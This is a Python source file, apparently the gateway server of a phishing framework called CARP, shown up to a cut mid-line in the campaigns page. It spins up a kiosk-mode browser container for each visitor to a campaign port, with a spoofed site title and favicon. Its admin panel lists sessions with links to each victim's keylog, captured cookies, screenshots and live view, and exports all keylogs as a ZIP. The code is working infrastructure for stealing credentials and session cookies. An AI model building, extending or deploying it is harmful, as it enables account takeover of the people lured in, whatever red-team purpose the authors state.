"""
Gateway app:
  Bootstrap (port 8080): create user container, set session cookie, redirect.
  Admin    (port 9080): tabbed UI — Sessions, Campaigns, Settings, Health.
  Heartbeat (port 9080): POST /heartbeat?session=<id> from user containers.

Campaign routing: each campaign has its own public port (e.g. 80, 81).
Traefik entrypoints web80-web99 forward to bootstrap; X-Forwarded-Port
tells bootstrap which campaign to use for the new session.
"""
import asyncio
import base64
import hmac
import json
import logging
import os
import re
import secrets
import sqlite3
import tempfile
import time
import zipfile
from contextlib import asynccontextmanager
from datetime import datetime, timezone
from html import escape as html_escape
from typing import Optional

logger = logging.getLogger("carp")

import docker
from fastapi import FastAPI, Form, Request, Response
from fastapi.responses import HTMLResponse, PlainTextResponse, RedirectResponse, StreamingResponse

import db
from config import (
    get_heartbeat_secret,
    hash_password,
    load_campaigns,
    load_settings,
    save_campaigns,
    save_settings,
    settings_file_exists,
    verify_password,
)

# ---------------------------------------------------------------------------
# Process-level constants
# ---------------------------------------------------------------------------
BOOTSTRAP_PORT = int(os.environ.get("BOOTSTRAP_PORT", "8080"))
ADMIN_PORT = int(os.environ.get("ADMIN_PORT", "9080"))
USER_IMAGE = os.environ.get("carp_USER_IMAGE", "carp-firefox:latest")
CONTAINER_PREFIX = "carp-user-"
SESSION_COOKIE_BASE = "session"


def _session_cookie_name(port: int) -> str:
    """Per-port cookie name so campaigns don't share session state across ports."""
    return f"session_{port}"
KEYLOGS_MOUNT_DEST = "/keylogs"
ICONS_MOUNT_DEST = "/icons"
DYNAMIC_YML_PATH = "/app/dynamic.yml"
PENDING_SESSION_TTL = 30.0
PROVISIONAL_COOKIE = "carp_prov"

# Container resource limits
CONTAINER_MEM_LIMIT = "1g"
CONTAINER_NANO_CPUS = 1_000_000_000  # 1 CPU core

# Per-IP rate limiting for cookie-less bootstrap requests
BOOTSTRAP_RATE_LIMIT = 5
BOOTSTRAP_RATE_WINDOW = 60.0

NO_SESSION_SUBRESOURCE_PATHS = frozenset(
    p.lower()
    for p in (
        "site.webmanifest",
        "manifest.json",
        "favicon.ico",
        "favicon.svg",
        "apple-touch-icon.png",
        "robots.txt",
    )
)

# ---------------------------------------------------------------------------
# Runtime state (module-level; one copy per uvicorn process)
# ---------------------------------------------------------------------------
docker_client: Optional[docker.DockerClient] = None
keylogs_host_path: Optional[str] = None
icons_host_path: Optional[str] = None
gateway_network_name: Optional[str] = None

# Session creation lock (used only in bootstrap process on port 8080)
_session_lock = None  # asyncio.Lock, initialized in lifespan

# CSRF token (generated per process at startup)
_csrf_token: str = ""

# Heartbeat shared secret (loaded from file, shared across processes)
_heartbeat_secret: str = ""

# Per-IP bootstrap rate limiter
_bootstrap_rate: dict[str, list[float]] = {}


def _check_bootstrap_rate(ip: str) -> bool:
    """Return True if the request is within rate limits."""
    now = time.time()
    timestamps = _bootstrap_rate.get(ip, [])
    timestamps = [t for t in timestamps if (now - t) < BOOTSTRAP_RATE_WINDOW]
    if len(timestamps) >= BOOTSTRAP_RATE_LIMIT:
        _bootstrap_rate[ip] = timestamps
        return False
    timestamps.append(now)
    _bootstrap_rate[ip] = timestamps
    return True


# ---------------------------------------------------------------------------
# Admin CSS / JS (inline; no external assets)
# ---------------------------------------------------------------------------
_CSS = """
<style>
*{box-sizing:border-box;margin:0;padding:0}
:root{
  --rb-bg:#050608;
  --rb-bg-surface:#0b1018;
  --rb-bg-surface-alt:#111826;
  --rb-border:#1f2933;
  --rb-text:#e5e7eb;
  --rb-text-muted:#9ca3af;
  --rb-primary:#6ea8fe;
  --rb-primary-hover:#0a58ca;
  --rb-accent:#f97316;
  --rb-accent-hover:#fdba74;
}
body{
  background:var(--rb-bg);
  color:var(--rb-text);
  font-family:'Segoe UI',system-ui,sans-serif;
  font-size:14px;
}
a{color:var(--rb-primary);text-decoration:none}
a:hover{text-decoration:underline;color:var(--rb-primary-hover)}
.navbar{
  background:var(--rb-bg-surface);
  border-bottom:1px solid var(--rb-border);
  padding:12px 24px;
  display:flex;
  align-items:center;
  gap:24px;
}
.brand{
  font-weight:700;
  font-size:16px;
  color:var(--rb-accent);
  letter-spacing:.06em;
  text-transform:none;
  position:relative;
  padding-right:14px;
}

.brand b { color: var(--rb-primary); font-weight: 700; }

.tabs{display:flex;gap:4px}
.nav-links{
  margin-left:auto;
  display:flex;
  gap:10px;
  font-size:13px;
  align-items:center;
}
.nav-link{color:var(--rb-accent)}
.nav-link:hover{color:var(--rb-accent-hover);text-decoration:none}
.tab{
  padding:6px 14px;
  border-radius:999px;
  color:var(--rb-text-muted);
  font-weight:500;
  font-size:13px;
  border:1px solid transparent;
}
.tab:hover{
  background:#111827;
  color:var(--rb-text);
  text-decoration:none;
}
.tab.active{
  background:var(--rb-primary);
  border-color:var(--rb-primary);
  color:#fff;
}
.content{padding:24px;max-width:1200px;margin:0 auto}
h1{font-size:18px;font-weight:600;margin-bottom:16px}
.section-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:16px}
table{width:100%;border-collapse:collapse}
th{
  background:var(--rb-bg-surface);
  color:var(--rb-text-muted);
  font-weight:500;
  padding:9px 12px;
  text-align:left;
  border-bottom:1px solid var(--rb-border);
  font-size:12px;
  text-transform:uppercase;
  letter-spacing:.04em;
}
td{
  padding:9px 12px;
  border-bottom:1px solid #111827;
  font-size:13px;
  vertical-align:middle;
}
tr:hover td{background:#111827}
.btn{
  display:inline-flex;
  align-items:center;
  padding:6px 14px;
  border-radius:999px;
  font-size:13px;
  font-weight:500;
  cursor:pointer;
  border:1px solid transparent;
  text-decoration:none;
  background:none;
}
.btn-primary{
  background:var(--rb-primary);
  border-color:var(--rb-primary);
  color:#fff;
}
.btn-primary:hover{
  background:var(--rb-primary-hover);
  border-color:var(--rb-primary-hover);
}
.btn-danger{background:#b91c1c;border-color:#b91c1c;color:#fff}
.btn-danger:hover{background:#dc2626}
.btn-secondary{
  background:#111827;
  border-color:var(--rb-border);
  color:var(--rb-text);
}
.btn-secondary:hover{background:#1b2534}
.btn-sm{padding:3px 10px;font-size:12px}
.btn-link{color:var(--rb-primary);padding:0;border:none;cursor:pointer;font-size:13px}
.btn-link:hover{text-decoration:underline;color:var(--rb-primary-hover)}
.bulk{display:flex;gap:8px;margin-bottom:14px;align-items:center;flex-wrap:wrap}
.badge{display:inline-block;padding:2px 8px;border-radius:12px;font-size:11px;font-weight:600}
.badge-green{background:#1a3a2a;color:#3fb950}
.badge-yellow{background:#3a2e0a;color:#d29922}
.badge-gray{background:#21262d;color:#8b949e}
.form-group{margin-bottom:14px}
label{
  display:block;
  margin-bottom:4px;
  color:var(--rb-text-muted);
  font-size:11px;
  font-weight:600;
  text-transform:uppercase;
  letter-spacing:.05em;
}
input[type=text],input[type=url],input[type=number],input[type=password],select{
  width:100%;
  padding:7px 10px;
  background:#020617;
  border:1px solid var(--rb-border);
  border-radius:6px;
  color:var(--rb-text);
  font-size:13px;
}
input:focus,select:focus{
  outline:none;
  border-color:var(--rb-primary);
  box-shadow:0 0 0 1px rgba(13,110,253,.5);
}
.card{
  background:var(--rb-bg-surface-alt);
  border:1px solid var(--rb-border);
  border-radius:10px;
  padding:16px;
  margin-bottom:16px;
  box-shadow:rgba(0,0,0,0.35) 0 10px 18px -12px;
}
.card-title{
  font-size:12px;
  font-weight:600;
  color:var(--rb-text-muted);
  text-transform:uppercase;
  letter-spacing:.08em;
  margin-bottom:6px;
}
.card-value{font-size:22px;font-weight:700}
.card-sub{font-size:12px;color:var(--rb-text-muted);margin-top:4px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(160px,1fr));gap:12px;margin-bottom:20px}
.alert{padding:10px 16px;border-radius:6px;margin-bottom:16px;font-size:13px}
.alert-success{background:#1a3a2a;border:1px solid #238636;color:#3fb950}
.alert-error{background:#3a1a1a;border:1px solid #b91c1c;color:#f87171}
.link-row{display:flex;align-items:center;gap:6px}
.link-row input{flex:1;font-family:monospace;font-size:12px;background:#020617;color:var(--rb-text)}
.overlay{display:none;position:fixed;inset:0;background:rgba(0,0,0,.6);z-index:100;align-items:center;justify-content:center}
.modal{
  background:var(--rb-bg-surface-alt);
  border:1px solid var(--rb-border);
  border-radius:10px;
  padding:24px;
  width:480px;
  max-width:95vw;
}
.modal h2{font-size:16px;margin-bottom:16px}
.modal-footer{display:flex;gap:8px;justify-content:flex-end;margin-top:16px}
.mono{font-family:monospace;font-size:12px;color:var(--rb-text-muted)}
</style>
"""

_JS = """
<script>
function openModal(){document.getElementById('camp-modal').style.display='flex'}
function closeModal(){document.getElementById('camp-modal').style.display='none'}
function addCampaign(){
  document.getElementById('modal-heading').textContent='Add Campaign';
  document.getElementById('cf').reset();
  document.getElementById('cf-action').value='add';
  document.getElementById('cf-id').readOnly=false;
  openModal();
}
function editCampaign(id,name,port,url,title,favicon){
  document.getElementById('modal-heading').textContent='Edit Campaign';
  document.getElementById('cf-action').value='edit';
  document.getElementById('cf-id').value=String(id);
  document.getElementById('cf-id').readOnly=true;
  document.getElementById('cf-name').value=String(name);
  document.getElementById('cf-port').value=port;
  document.getElementById('cf-url').value=String(url);
  document.getElementById('cf-title').value=String(title);
  document.getElementById('cf-favicon').value=String(favicon);
  openModal();
}
function copyLink(text){
  navigator.clipboard.writeText(text).catch(()=>{});
  var btn=event.target;var orig=btn.textContent;btn.textContent='Copied!';
  setTimeout(function(){btn.textContent=orig},1500);
}
document.addEventListener('DOMContentLoaded',function(){
  var sa=document.getElementById('select-all');
  if(sa)sa.addEventListener('change',function(){
    document.querySelectorAll('.sc').forEach(function(c){c.checked=sa.checked});
  });
});
</script>
"""


# ---------------------------------------------------------------------------
# Security helpers
# ---------------------------------------------------------------------------
def _js_str_attr(val: str) -> str:
    """Produce a JS string literal safe for embedding in an HTML double-quoted attribute."""
    return html_escape(json.dumps(val), quote=True)


def _csrf_field() -> str:
    return f'<input type="hidden" name="_csrf" value="{html_escape(_csrf_token)}">'


def _csrf_valid(token: str) -> bool:
    if not _csrf_token:
        return False
    return hmac.compare_digest(str(token), _csrf_token)


# ---------------------------------------------------------------------------
# HTML layout helper
# ---------------------------------------------------------------------------
def _layout(title: str, active: str, body: str, msg: str = "", msg_type: str = "success") -> str:
    if msg_type not in ("success", "error"):
        msg_type = "success"
    tabs = [
        ("Sessions", "/admin", "sessions"),
        ("Campaigns", "/admin/campaigns", "campaigns"),
        ("Settings", "/admin/settings", "settings"),
        ("Health", "/admin/health", "health"),
        ('README', 'https://github.com/rootandbeer/carp', 'README'),
    ]
    nav = "".join(
        f'<a href="{u}" class="tab{" active" if active == k else ""}">{n}</a>'
        for n, u, k in tabs
    )
    flash = f'<div class="alert alert-{msg_type}">{html_escape(msg)}</div>' if msg else ""
    return f"""<!DOCTYPE html>
<html lang="en">
<head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{html_escape(title)} – root&beer: Catch&Release Phramework</title>{_CSS}</head>
<body>
<nav class="navbar"><span class="brand"><B>CARP</B> Catch&Release Phramework <B>&lt;°))))&gt;&lt;</B></span>
<div class="tabs">{nav}</div>
  <div class="nav-links">
    <a href="https://rootandbeer.com" target="_blank" rel="noopener" class="nav-link">rootandbeer.com</a> |
    <a href="https://github.com/rootandbeer/carp" target="_blank" rel="noopener" class="nav-link">GitHub</a>
  </div>
</nav>
<main class="content">{flash}{body}</main>
{_JS}
</body></html>"""


# ---------------------------------------------------------------------------
# Traefik dynamic config generation
# ---------------------------------------------------------------------------
def write_dynamic_yml(campaigns: list[dict]) -> None:
    """Generate /app/dynamic.yml with a router per campaign port → bootstrap."""
    lines = ["http:", "  routers:"]
    for c in campaigns:
        port = int(c["port"])
        safe_id = re.sub(r"[^a-zA-Z0-9-]", "-", str(c.get("id", port)))
        lines += [
            f"    campaign-{safe_id}:",
            f'      rule: "PathPrefix(`/`)"',
            f"      priority: 1",
            f"      service: bootstrap",
            f"      entryPoints:",
            f"        - web{port}",
        ]
    if not campaigns:
        # Backward-compat: if no campaigns, route port 80 to bootstrap
        lines += [
            "    campaign-default:",
            '      rule: "PathPrefix(`/`)"',
            "      priority: 1",
            "      service: bootstrap",
            "      entryPoints:",
            "        - web80",
        ]
    lines += [
        "  services:",
        "    bootstrap:",
        "      loadBalancer:",
        "        servers:",
        '          - url: "http://127.0.0.1:8080"',
        "        passHostHeader: true",
    ]
    content = "\n".join(lines) + "\n"
    tmp = DYNAMIC_YML_PATH + ".tmp"
    with open(tmp, "w") as f:
        f.write(content)
    os.replace(tmp, DYNAMIC_YML_PATH)


# ---------------------------------------------------------------------------
# Docker helpers
# ---------------------------------------------------------------------------
def discover_host_paths_and_network() -> None:
    global keylogs_host_path, icons_host_path, gateway_network_name
    cid = os.environ.get("HOSTNAME")
    if not cid or not docker_client:
        return
    try:
        container = docker_client.containers.get(cid)
        for m in container.attrs.get("Mounts") or []:
            dest = m.get("Destination") or m.get("Type")
            if dest == KEYLOGS_MOUNT_DEST:
                keylogs_host_path = m.get("Source")
            elif dest == ICONS_MOUNT_DEST:
                icons_host_path = m.get("Source")
        nets = container.attrs.get("NetworkSettings", {}).get("Networks") or {}
        if nets:
            gateway_network_name = next(iter(nets.keys()))
    except Exception:
        logger.exception("Failed to discover host paths/network")


def get_session_from_cookie(cookie_header: Optional[str], port: int = 80) -> Optional[str]:
    """Read the per-port session cookie (session_<port>=<id>)."""
    if not cookie_header:
        return None
    cookie_name = _session_cookie_name(port)
    for part in cookie_header.split(";"):
        part = part.strip()
        if part.startswith(f"{cookie_name}="):
            val = part[len(cookie_name) + 1:].strip()
            if val and re.match(r"^[A-Za-z0-9_-]+$", val):
                return val
    return None


def container_exists_for_session(session: str) -> bool:
    if not docker_client:
        return False
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                return True
    except Exception:
        logger.exception("Docker error checking container for session %s", session)
    return False


def _parse_created_ts(created_str: str) -> float:
    try:
        dt = datetime.strptime(created_str, "%Y-%m-%d %H:%M:%S")
        return dt.replace(tzinfo=timezone.utc).timestamp()
    except Exception:
        return time.time()


def _format_last_seen(ts: Optional[float]) -> str:
    if ts is None:
        return "—"
    age = time.time() - ts
    if age < 60:
        return f"{int(age)}s ago"
    if age < 3600:
        return f"{int(age / 60)}m ago"
    return f"{int(age / 3600)}h ago"


def list_user_containers() -> list[dict]:
    if not docker_client:
        return []
    all_ls = db.get_all_last_seen()
    out = []
    try:
        for c in docker_client.containers.list(filters={"label": "carp.session"}):
            session = c.labels.get("carp.session")
            if not session or c.status != "running":
                continue
            created = c.attrs.get("Created", "")[:19].replace("T", " ")
            created_ts = _parse_created_ts(created)
            out.append({
                "session_id": session,
                "container_name": c.name,
                "created_time": created,
                "created_ts": created_ts,
                "last_seen": _format_last_seen(all_ls.get(session)),
                "last_seen_ts": all_ls.get(session),
                "campaign_id": c.labels.get("carp.campaign", ""),
                "campaign_port": c.labels.get("carp.port", "80"),
            })
    except Exception:
        logger.exception("Docker error listing user containers")
    return out


def get_container_campaign_port(session: str) -> int:
    if not docker_client:
        return 80
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                return int(c.labels.get("carp.port", "80"))
    except Exception:
        logger.exception("Docker error getting campaign port for session %s", session)
    return 80


def get_container_ip(session: str) -> Optional[str]:
    if not docker_client:
        return None
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                nets = c.attrs.get("NetworkSettings", {}).get("Networks") or {}
                if gateway_network_name and gateway_network_name in nets:
                    return nets[gateway_network_name].get("IPAddress")
                if nets:
                    return next(iter(nets.values())).get("IPAddress")
    except Exception:
        logger.exception("Docker error getting IP for session %s", session)
    return None


def kill_container(session: str) -> bool:
    if not docker_client:
        return False
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            try:
                c.stop(timeout=5)
            except Exception:
                logger.warning("Failed to stop container for session %s, forcing remove", session)
            try:
                c.remove(force=True)
            except Exception:
                logger.exception("Failed to remove container for session %s", session)
            return True
    except Exception:
        logger.exception("Docker error killing container for session %s", session)
    return False


def list_icon_files() -> list[str]:
    try:
        return sorted(
            f for f in os.listdir(ICONS_MOUNT_DEST)
            if os.path.isfile(os.path.join(ICONS_MOUNT_DEST, f))
        )
    except OSError:
        return []


def take_screenshot(session: str) -> bool:
    """Execute a screenshot capture inside the user container."""
    if not docker_client:
        return False
    try:
        for c in docker_client.containers.list(filters={"label": f"carp.session={session}"}):
            if c.status == "running":
                exit_code, _ = c.exec_run(
                    ["import", "-window", "root", "-display", ":0", "/opt/carp-data/screenshot.png"]
                )
                return exit_code == 0
    except Exception:
        logger.exception("Failed to take screenshot for session %s", session)
    return False


def create_user_container(session: str, campaign: Optional[dict]) -> None:
    if not docker_client or not keylogs_host_path:
        raise RuntimeError("Docker or keylogs path not configured")
    session_dir = os.path.join(KEYLOGS_MOUNT_DEST, session)
    os.makedirs(session_dir, exist_ok=True)
    try:
        with open(os.path.join(session_dir, "keylog.txt"), "a"):
            pass
    except OSError:
        pass
    session_dir_host = f"{keylogs_host_path.rstrip('/')}/{session}"
    volumes = [f"{session_dir_host}:/opt/carp-data:rw"]
    if icons_host_path:
        volumes.append(f"{icons_host_path.rstrip('/')}:/opt/carp-custom-icons:ro")

    if campaign:
        title = campaign.get("website_title", "")
        favicon = campaign.get("favicon_filename", "")
        url = campaign.get("website_url", "")
        campaign_id = campaign.get("id", "")
        campaign_port = str(campaign.get("port", 80))
    else:
        title = os.environ.get("WEBSITE_TITLE", "")
        favicon = os.environ.get("WEBSITE_FAVICON", "")
        url = os.environ.get("WEBSITE_URL", "")
        campaign_id = ""
        campaign_port = "80"

    # Build heartbeat URL using gateway hostname (accessible from Docker network)
    heartbeat_url = f"http://carp-gateway:{ADMIN_PORT}/heartbeat"

    env = {
        "APP_NAME": title,
        "FAVICON_FILENAME": favicon,
        "FF_OPEN_URL": url,
        "FF_KIOSK": "1",
        "TITLE": title,
        "carp_SESSION_ID": session,
        "GATEWAY_HEARTBEAT_URL": heartbeat_url,
        "GATEWAY_HEARTBEAT_SECRET": _heartbeat_secret,
    }
    # Per-port cookie name prevents cross-campaign cookie collisions
    cookie_name = _session_cookie_name(int(campaign_port))
    cookie_regex = f"{cookie_name}={re.escape(session)}"
    labels = {
        f"traefik.http.routers.user-{session}.rule": f'HeaderRegexp(`Cookie`, `{cookie_regex}`)',
        f"traefik.http.routers.user-{session}.priority": "10",
        f"traefik.http.routers.user-{session}.service": f"user-{session}",
        # Restrict this router to the campaign's entrypoint so it never
        # matches requests arriving on a different campaign's port.
        f"traefik.http.routers.user-{session}.entryPoints": f"web{campaign_port}",
        f"traefik.http.services.user-{session}.loadbalancer.server.port": "5800",
        "carp.session": session,
        "carp.campaign": campaign_id,
        "carp.port": campaign_port,
    }
    docker_client.containers.run(
        image=USER_IMAGE,
        name=f"{CONTAINER_PREFIX}{session}",
        environment=env,
        labels=labels,
        volumes=volumes,
        network=gateway_network_name or "carp_ephemeral_net",
        detach=True,
        remove=False,
        shm_size=2 * 1024 * 1024 * 1024,
        mem_limit=CONTAINER_MEM_LIMIT,
        nano_cpus=CONTAINER_NANO_CPUS,
        restart_policy={"Name": "on-failure", "MaximumRetryCount": 2},
    )


# ---------------------------------------------------------------------------
# Bootstrap helpers
# ---------------------------------------------------------------------------
def get_forwarded_port(request: Request) -> int:
    fwd = request.headers.get("x-forwarded-port", "")
    if fwd:
        try:
            return int(fwd.split(",")[0].strip())
        except ValueError:
            pass
    server = request.scope.get("server")
    return int(server[1]) if server else 80


def get_campaign_for_port(port: int) -> Optional[dict]:
    for c in load_campaigns():
        if int(c.get("port", 0)) == port:
            return c
    return None


def _get_provisional_token(cookie_header: Optional[str]) -> Optional[str]:
    if not cookie_header:
        return None
    for part in cookie_header.split(";"):
        part = part.strip()
        if part.startswith(f"{PROVISIONAL_COOKIE}="):
            val = part[len(PROVISIONAL_COOKIE) + 1:].strip()
            if val and re.match(r"^[A-Za-z0-9_-]+$", val):
                return val
    return None


def _prune_expired_pending() -> None:
    db.prune_expired_pending(PENDING_SESSION_TTL)


async def _create_container_background(prov_token: str, campaign: Optional[dict]) -> None:
    try:
        async with _session_lock:
            session_id, status = db.get_pending(prov_token)
            if status == "ready":
                return
            settings = load_settings()
            if settings["max_sessions"] > 0:
                count = await asyncio.to_thread(list_user_containers)
                if len(count) >= settings["max_sessions"]:
                    db.delete_pending(prov_token)
                    return
            session = secrets.token_urlsafe(16)
            await asyncio.to_thread(create_user_container, session, campaign)
            db.set_pending_ready(prov_token, session)
    except Exception as exc:
        logger.error("Failed to create container for token %s: %s", prov_token, exc)
        db.delete_pending(prov_token)


# ---------------------------------------------------------------------------
# Admin auth dependency
# ---------------------------------------------------------------------------
def _check_admin_auth(request: Request) -> Optional[Response]:
    """Return a 401 Response if admin_password is set and auth fails; None if OK."""
    stored = load_settings().get("admin_password", "")
    if not stored:
        return None
    auth = request.headers.get("authorization", "")
    if auth.startswith("Basic "):
        try:
            decoded = base64.b64decode(auth[6:]).decode("utf-8")
            _, _, provided = decoded.partition(":")
            if verify_password(provided, stored):
                return None
        except Exception:
            pass
    return Response(
        content="Unauthorized",
        status_code=401,
        headers={"WWW-Authenticate": 'Basic realm="carp Admin"'},
    )


def _get_operator(request: Request) -> str:
    """Extract operator username from Basic auth header."""
    auth = request.headers.get("authorization", "")
    if auth.startswith("Basic "):
        try:
            decoded = base64.b64decode(auth[6:]).decode("utf-8")
            username, _, _ = decoded.partition(":")
            return username or "admin"
        except Exception:
            pass
    return "anonymous"


def _is_admin(request: Request) -> bool:
    server = request.scope.get("server")
    if server:
        return int(server[1]) == ADMIN_PORT
    return False


# ---------------------------------------------------------------------------
# Background tasks
# ---------------------------------------------------------------------------
async def _auto_idle_reap_loop() -> None:
    """Kill idle sessions and garbage-collect stopped containers periodically."""
    while True:
        await asyncio.sleep(120)
        try:
            settings = load_settings()
            threshold = settings["idle_timeout_minutes"] * 60
            now = time.time()
            containers = await asyncio.to_thread(list_user_containers)
            killed_sids: list[str] = []
            for r in containers:
                sid = r["session_id"]
                last_ts = r.get("last_seen_ts") or r["created_ts"]
                if (now - last_ts) > threshold:
                    if await asyncio.to_thread(kill_container, sid):
                        killed_sids.append(sid)
            if killed_sids:
                db.delete_last_seen_batch(killed_sids)
                db.append_audit(f"auto-idle-reap count={len(killed_sids)} threshold_min={settings['idle_timeout_minutes']}")
                logger.info("Auto-reaped %d idle sessions", len(killed_sids))

            # Prune last_seen entries for sessions that no longer have a running container
            live_ids = {r["session_id"] for r in await asyncio.to_thread(list_user_containers)}
            db.prune_last_seen_not_in(live_ids)

            # Prune expired pending sessions
            db.prune_expired_pending(PENDING_SESSION_TTL)

            # Remove stopped/exited containers with the carp.session label
            await asyncio.to_thread(_gc_stopped_containers)
        except Exception:
            logger.exception("Error in auto-idle-reap loop")


def _gc_stopped_containers() -> None:
    """Remove carp user containers that are no longer running."""
    if not docker_client:
        return
    try:
        for c in docker_client.containers.list(all=True, filters={"label": "carp.session"}):
            if c.status in ("exited", "dead", "created"):
                try:
                    c.remove(force=True)
                except Exception:
                    logger.warning("Failed to GC container %s", c.name)
    except Exception:
        logger.exception("Docker error during stopped-container GC")


# ---------------------------------------------------------------------------
# Lifespan
# ---------------------------------------------------------------------------
@asynccontextmanager
async def lifespan(app: FastAPI):
    global docker_client, _csrf_token, _heartbeat_secret, _session_lock

    db.init_db()

    try:
        docker_client = docker.from_env()
        discover_host_paths_and_network()
    except Exception:
        logger.exception("Failed to connect to Docker")
        docker_client = None

    _session_lock = asyncio.Lock()
    _csrf_token = secrets.token_urlsafe(32)
    _heartbeat_secret = get_heartbeat_secret()

    import fcntl
    lock_path = os.path.join(os.environ.get("CONFIG_DIR", "/config"), ".init.lock")
    with open(lock_path, "w") as lock_fh:
        fcntl.flock(lock_fh, fcntl.LOCK_EX)
        if not settings_file_exists():
            raw_password = secrets.token_urlsafe(16)
            initial_settings = {
                "idle_timeout_minutes": 60,
                "max_sessions": 0,
                "admin_password": hash_password(raw_password),
                "port_range_min": 80,
                "port_range_max": 99,
            }
            save_settings(initial_settings)
            logger.warning(
                "FIRST BOOT: admin password generated. "
                "Login at /admin with username 'admin' and password: %s",
                raw_password,
            )
            print(
                f"\n{'=' * 60}\n"
                f"  CARP ADMIN PASSWORD (first boot)\n"
                f"  Username: admin\n"
                f"  Password: {raw_password}\n"
                f"  Change or disable at Settings > Admin Authentication\n"
                f"{'=' * 60}\n",
                flush=True,
            )

    # Migrate last_seen.json to SQLite (one-time, idempotent)
    db.migrate_last_seen_json()

    # Generate initial dynamic.yml from current campaigns
    try:
        write_dynamic_yml(load_campaigns())
    except Exception:
        logger.exception("Failed to write initial dynamic.yml")

    # Start periodic background tasks (only meaningful in admin process)
    reap_task = asyncio.create_task(_auto_idle_reap_loop())
    yield
    reap_task.cancel()
    if docker_client:
        docker_client.close()


app = FastAPI(lifespan=lifespan)


# ===========================================================================
# ADMIN ROUTES
# ===========================================================================

# ---------------------------------------------------------------------------
# Sessions tab
# ---------------------------------------------------------------------------
@app.get("/admin", response_class=HTMLResponse)
async def admin_sessions(request: Request, msg: str = "", msg_type: str = "success"):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    rows = list_user_containers()
    table_rows = ""
    for r in rows:
        sid = r["session_id"]
        short = sid[:12] + "…"
        cmp = html_escape(r["campaign_id"] or "—")
        port = html_escape(r["campaign_port"])
        table_rows += (
            f'<tr>'
            f'<td><input type="checkbox" class="sc" name="sessions" value="{html_escape(sid)}"></td>'
            f'<td><span class="mono" title="{html_escape(sid)}">{short}</span></td>'
            f'<td>{cmp}</td>'
            f'<td>{port}</td>'
            f'<td class="mono">{html_escape(r["created_time"])}</td>'
            f'<td>{html_escape(r["last_seen"])}</td>'
            f'<td><a href="/admin/view-frame/{html_escape(sid)}" target="_blank" class="btn btn-secondary btn-sm">View</a></td>'
            f'<td><a href="/admin/keylog/{html_escape(sid)}" target="_blank" class="btn btn-secondary btn-sm">Keylog</a></td>'
            f'<td><a href="/admin/cookies/{html_escape(sid)}" target="_blank" class="btn btn-secondary btn-sm">Cookies</a></td>'
            f'<td><a href="/admin/screenshot/{html_escape(sid)}" target="_blank" class="btn btn-secondary btn-sm">Screenshot</a></td>'
            f'</tr>'
        )

    count = len(rows)
    body = f"""
<div class="section-header">
  <h1>Sessions <span class="badge badge-{"green" if count else "gray"}">{count} running</span></h1>
  <a href="/admin/export/keylogs.zip" class="btn btn-secondary">⬇ Export All Keylogs (ZIP)</a>
</div>
<form method="post" id="bulk-form">
{_csrf_field()}
<div class="bulk">
  <label style="display:flex;align-items:center;gap:6px;color:#8b949e;cursor:pointer">
    <input type="checkbox" id="select-all"> Select all
  </label>
  <button class="btn btn-danger btn-sm" formaction="/admin/kill-selected"
    onclick="return confirm('Kill selected sessions?')">Kill Selected</button>
  <button class="btn btn-danger btn-sm" formaction="/admin/kill-all"
    onclick="return confirm('Kill ALL running sessions?')">Kill All</button>
  <button class="btn btn-secondary btn-sm" formaction="/admin/kill-idle"
    onclick="return confirm('Kill all idle sessions?')">Kill Idle</button>
</div>
<table>
  <thead><tr>
    <th style="width:32px"></th>
    <th>Session</th><th>Campaign</th><th>Port</th>
    <th>Created</th><th>Last Seen</th>
    <th>View</th><th>Keylog</th><th>Cookies</th><th>Screenshot</th>
  </tr></thead>
  <tbody>{table_rows if table_rows else "<tr><td colspan='11' style='color:#8b949e;text-align:center;padding:24px'>No active sessions</td></tr>"}</tbody>
</table>
</form>"""
    return HTMLResponse(_layout("Sessions", "sessions", body, msg, msg_type))


# ---------------------------------------------------------------------------
# Campaigns tab
# ---------------------------------------------------------------------------
@app.get("/admin/campaigns", response_class=HTMLResponse)
async def admin_campaigns(request: Request, msg: str = "", msg_type: str = "success"):
    if not _is_admin(request):
        return HTMLResponse("<p>Admin only on admin port.</p>", status_code=403)
    auth_resp = _check_admin_auth(request)
    if auth_resp:
        return auth_resp

    campaigns = load_campaigns()
    settings = load_settings()
    pmin = settings["port_range_min"]
    pmax = settings["port_range_max"]
    hostname = request.url.hostname or "localhost"
    icons = list_icon_files()

    csrf = _csrf_field()
    rows = ""
    for c in campaigns:
        raw_id = str(c.get("id", ""))
        raw_name = str(c.get("name", ""))
        port = int(c.get("port", 0))
        raw_url = str(c.get("website_url", ""))
        raw_title = str(c.get("website_title", ""))
        raw_favicon = str(c.get("favicon_filename", ""))
        cid = html_escape(raw_id)
        name = html_escape(raw_name)
        url = html_escape(raw_url)
        title = html_escape(raw_title)
        favicon = html_escape(raw_favicon)
        link = f"http://{hostname}:{port}"
        link_esc = html_escape(link)
        js_args = ",".join([
            _js_str_attr(raw_id), _js_str_attr(raw_name), str(port),
            _js_str_attr(raw_url), _js_str_attr(raw_title), _js_str_attr(raw_favicon),
        ])
        rows += (
            f"<tr>"
            f"<td><span class='mono'>{cid}</span></td>"
            f"<td>{name}</td>"
            f"<td><span class='badge badge-green'>:{port}</span></td>"
            f"<td class='mono' style='font-size:11px;max-width:180px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap'>{url}</td>"
            f"<td>{title}</td>"
            f"<td>{favicon if favicon else '—'}</td>"
            f"<td><div class='link-row'>"
            f"<input type='text' readonly value='{link_esc}' style='width:160px'>"
            f"<button type='button' class='btn btn-secondary btn-sm' onclick=\"copyLink('{link_esc}')\">Copy</button>"
            f"</div></td>"
            f"<td style='white-space:nowrap'>"
            f"<button type='button' class='btn btn-secondary btn-sm' "
            f"onclick=\"editCampaign({js_args})\">Edit</button> "
            f"<form method='post' action='/admin/campaigns/delete/{cid}' style='display:inline'>{csrf}"
